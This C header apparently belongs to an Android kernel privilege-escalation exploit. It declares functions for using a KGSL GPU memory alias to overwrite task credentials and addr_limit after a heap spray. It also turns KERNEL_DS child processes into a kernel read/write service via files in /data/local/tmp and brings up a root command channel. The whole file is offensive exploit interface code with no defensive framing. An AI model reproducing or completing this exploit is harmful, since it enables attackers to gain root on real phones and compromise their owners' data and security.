#ifndef ADDR_LIMIT_ROUTE_H
#define ADDR_LIMIT_ROUTE_H

#include <stddef.h>
#include <stdint.h>
#include <sys/types.h>

struct target_profile;

/* One reclaimed task_struct, addressed through its KGSL alias. */
struct addr_limit_task {
    uint64_t page;   /* KGSL alias of the reclaimed task page */
    uint64_t cred;   /* credential, kernel VA */
    pid_t pid;
    int idx;
};

/* Operations main.c lends to the route. */
struct addr_limit_host {
    const struct target_profile *profile;
    void *opaque;
    int (*gpu_read)(void *opaque, uint64_t src, uint32_t *out, int nwords);
    int (*gpu_write)(void *opaque, uint64_t dst, const uint32_t *values,
                     int nwords);
    int (*write_addr_limit)(void *opaque, uint64_t task_alias, uint64_t value);
    int (*perm_arm)(void *opaque, const struct addr_limit_task *task,
                    uint64_t task_kva, int trigger);
    int (*find_tasks)(void *opaque, struct addr_limit_task *out, size_t cap,
                      size_t *count);
    int (*task_is_root)(pid_t pid);
    int (*env_flag)(const char *name, int default_value);
    void (*release)(void *opaque, int idx);
};

/* Create the shared per-child state and the helper files before the spray. */
int addr_limit_prepare(const struct target_profile *profile, int children);

/* Mark a child's credential as already rooted through the GPU window and
 * arm it to exec the watcher as soon as it is woken with USER_DS. */
int addr_limit_wake_prewritten(int idx);

/* Turn a KERNEL_DS child into a kernel read/write service.
 * op 1: kernel -> /data/local/tmp/kread
 * op 2: /data/local/tmp/kwrite -> kernel
 * op 3: kernel -> /data/local/tmp/kimage.bin (sequential) */
int addr_limit_krw(int idx, int op, uint64_t addr, uint64_t len);
int addr_limit_krw_fds(int *kread_r, int *kwrite_w);
int addr_limit_krw_arm(int idx);

/* Child side, entered after the wake.  Never returns. */
void addr_limit_child(int idx);

/* Parent side.  Returns 0 once the root command channel is up. */
int addr_limit_run(struct addr_limit_host *host,
                   const struct addr_limit_task *candidates,
                   size_t candidate_count,
                   struct addr_limit_task *root_out);

#endif

/* Probe-side helpers: the state array lives in an anonymous mapping, so
 * patchinit needs its base and element size rather than recomputing them. */
void *addr_limit_state_base(void);
size_t addr_limit_state_elem(void);
